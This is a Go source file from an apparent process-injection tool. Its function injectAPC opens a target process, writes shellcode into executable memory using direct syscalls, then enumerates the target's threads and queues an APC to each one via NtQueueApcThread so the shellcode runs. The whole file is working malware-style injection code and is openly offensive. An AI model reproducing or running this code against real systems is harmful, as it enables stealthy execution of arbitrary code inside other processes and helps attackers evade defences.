//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"unsafe"
)

// injectAPC queues a user-mode APC to every alertable thread in the target
// process.  APC injection requires a thread to enter an alertable wait (e.g.
// SleepEx, WaitForSingleObjectEx, MsgWaitForMultipleObjectsEx).  Queuing to
// all threads maximises the chance that at least one is alertable.
//
// Flow:
//  1. Open process (NtOpenProcess)
//  2. Alloc RW → write shellcode → RX (direct syscalls)
//  3. Enumerate threads via CreateToolhelp32Snapshot
//  4. For each thread in target pid: OpenThread → NtQueueApcThread → CloseHandle
func injectAPC(sc []byte, opts Options) error {
	hProc, err := openTarget(opts.PID)
	if err != nil {
		return err
	}
	defer closeHandle(hProc)

	addr, err := allocWriteProtect(hProc, sc)
	zero(sc)
	if err != nil {
		return err
	}

	snap, _, _ := procCreateToolhelp32Snap.Call(0x4, 0) // TH32CS_SNAPTHREAD
	if snap == ^uintptr(0) {
		return fmt.Errorf("CreateToolhelp32Snapshot failed")
	}
	defer procCloseHandleKernel.Call(snap)

	var te threadEntry32
	te.dwSize = uint32(unsafe.Sizeof(te))
	r, _, _ := procThread32First.Call(snap, uintptr(unsafe.Pointer(&te)))

	queued := 0
	for r != 0 {
		if te.th32OwnerProcessID == opts.PID {
			hThread := openThreadHandle(te.th32ThreadID)
			if hThread != 0 {
				winsys.DoSyscall(winsys.SSNNtQueueApcThread,
					hThread,
					addr,    // ApcRoutine — shellcode entry point
					addr,    // ApcArgument1 (passed as first arg; ignored by most shellcode)
					0, 0,    // ApcArgument2, ApcArgument3
					0, 0, 0, 0, 0, 0)
				closeHandle(hThread)
				queued++
			}
		}
		te.dwSize = uint32(unsafe.Sizeof(te))
		r, _, _ = procThread32Next.Call(snap, uintptr(unsafe.Pointer(&te)))
	}

	if queued == 0 {
		return fmt.Errorf("no threads found in pid %d", opts.PID)
	}
	return nil
}
